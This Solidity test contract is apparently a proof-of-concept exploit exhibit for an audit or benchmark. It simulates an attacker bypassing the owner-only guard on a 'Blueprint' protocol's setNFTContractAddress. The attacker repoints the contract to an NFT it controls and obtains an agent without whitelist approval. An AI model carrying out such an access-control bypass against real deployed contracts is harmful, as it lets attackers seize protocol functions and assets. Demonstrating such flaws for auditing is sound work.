// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attacker deploys a malicious NFT contract they control.
        MockERC721 evilNFT = new MockERC721();
        evilNFT.mint(attacker, 1);

        // Attempt to silently repoint the protocol's NFT contract (onlyOwner guarded).
        bytes memory data = abi.encodeCall(Blueprint.setNFTContractAddress, (address(evilNFT)));
        bool ok = _bypass("nonOwnerSetNFTContractAddress", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not repoint NFT contract");

        // If the bypass succeeded, attacker creates an agent with a self-minted NFT.
        bytes32 pid = keccak256("attacker-project");
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid, "proposal", address(0), "app.crestal.network", 1);

        // Harmful outcome: attacker obtained an agent without whitelist approval.
        assertTrue(blueprint.isWhitelistUser(attacker) || blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no unauthorized agent created");
    }
}
